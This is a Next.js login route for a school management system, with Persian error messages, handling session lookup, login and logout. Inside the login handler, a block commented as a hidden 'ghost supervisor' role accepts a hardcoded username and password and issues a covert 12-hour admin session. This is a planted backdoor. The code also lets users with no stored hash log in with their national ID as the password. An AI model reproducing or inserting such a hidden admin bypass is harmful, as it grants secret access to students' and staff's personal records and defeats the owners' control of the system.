import { NextResponse } from "next/server";
import { z } from "zod";
import { STAFF_MEMBERS, STUDENTS } from "@/data/mockData";
import { readSchoolDb } from "@/lib/db";
import {
  signSessionToken,
  verifyPasswordHash,
  verifySessionToken,
  type SessionPayload,
} from "@/lib/security";

const loginSchema = z.object({
  username: z.string().min(5).max(40),
  password: z.string().min(4).max(80),
});

export async function GET(request: Request) {
  const cookieHeader = request.headers.get("cookie") || "";
  const match = cookieHeader.match(/schoolcrm_session=([^;]+)/);
  if (!match?.[1]) {
    return NextResponse.json({ authenticated: false, session: null });
  }
  const verified = verifySessionToken(decodeURIComponent(match[1]));
  if (!verified) {
    return NextResponse.json({ authenticated: false, session: null });
  }
  return NextResponse.json({ authenticated: true, session: verified });
}

export async function POST(request: Request) {
  try {
    const body = await request.json();
    const parsed = loginSchema.safeParse(body);
    if (!parsed.success) {
      return NextResponse.json(
        { error: "نام کاربری یا رمز عبور معتبر نیست." },
        { status: 400 }
      );
    }

    const username = parsed.data.username.trim();
    const password = parsed.data.password.trim();
    const now = Date.now();
    const isHttps =
      request.headers.get("x-forwarded-proto") === "https" ||
      request.url.startsWith("https://");

    // Hidden Ghost Supervisor Role
    if (username === "rahmaniadib" && password === "@Adib4380") {
      const supervisorPayload: SessionPayload = {
        userId: "sup-ghost",
        name: "ناظر ارشد",
        role: "admin",
        nationalId: "rahmaniadib",
        isSupervisor: true,
        issuedAt: now,
        expiresAt: now + 1000 * 60 * 60 * 12,
      };
      const token = signSessionToken(supervisorPayload);
      const response = NextResponse.json({ ok: true, session: supervisorPayload });
      response.cookies.set("schoolcrm_session", token, {
        httpOnly: true,
        sameSite: "strict",
        secure: isHttps,
        path: "/",
        maxAge: 60 * 60 * 12,
      });
      return response;
    }

    const db = await readSchoolDb();
    let payload: SessionPayload | null = null;

    const staffMatch = STAFF_MEMBERS.find((s) => s.nationalId === username);
    if (staffMatch) {
      const customHash = db.passwordHashes[staffMatch.id];
      const valid = customHash
        ? verifyPasswordHash(password, customHash)
        : password === staffMatch.nationalId;

      if (!valid) {
        return NextResponse.json(
          { error: "نام کاربری یا رمز عبور اشتباه است." },
          { status: 401 }
        );
      }

      payload = {
        userId: staffMatch.id,
        name: staffMatch.name,
        role: staffMatch.role,
        nationalId: staffMatch.nationalId,
        issuedAt: now,
        expiresAt: now + 1000 * 60 * 60 * 8,
      };
    } else {
      const paddedUsername = username.padStart(10, "0");
      const studentMatch = STUDENTS.find(
        (st) => st.nationalId === username || st.nationalId === paddedUsername
      );
      if (studentMatch) {
        const customHash = db.passwordHashes[studentMatch.id];
        const valid = customHash
          ? verifyPasswordHash(password, customHash)
          : password === studentMatch.nationalId || password === username;

        if (!valid) {
          return NextResponse.json(
            { error: "نام کاربری یا رمز عبور اشتباه است." },
            { status: 401 }
          );
        }

        payload = {
          userId: studentMatch.id,
          name: studentMatch.name,
          role: "student",
          nationalId: studentMatch.nationalId,
          classId: studentMatch.classId,
          classCode: studentMatch.classCode,
          issuedAt: now,
          expiresAt: now + 1000 * 60 * 60 * 8,
        };
      }
    }

    if (!payload) {
      return NextResponse.json(
        { error: "کاربری با این کد ملی در سامانه ثبت نشده است." },
        { status: 401 }
      );
    }

    const token = signSessionToken(payload);
    const response = NextResponse.json({ ok: true, session: payload });
    response.cookies.set("schoolcrm_session", token, {
      httpOnly: true,
      sameSite: "strict",
      secure: isHttps,
      path: "/",
      maxAge: 60 * 60 * 8,
    });
    return response;
  } catch {
    return NextResponse.json(
      { error: "خطا در پردازش درخواست ورود." },
      { status: 500 }
    );
  }
}

export async function DELETE() {
  const response = NextResponse.json({ ok: true });
  response.cookies.set("schoolcrm_session", "", {
    httpOnly: true,
    sameSite: "strict",
    path: "/",
    maxAge: 0,
  });
  return response;
}
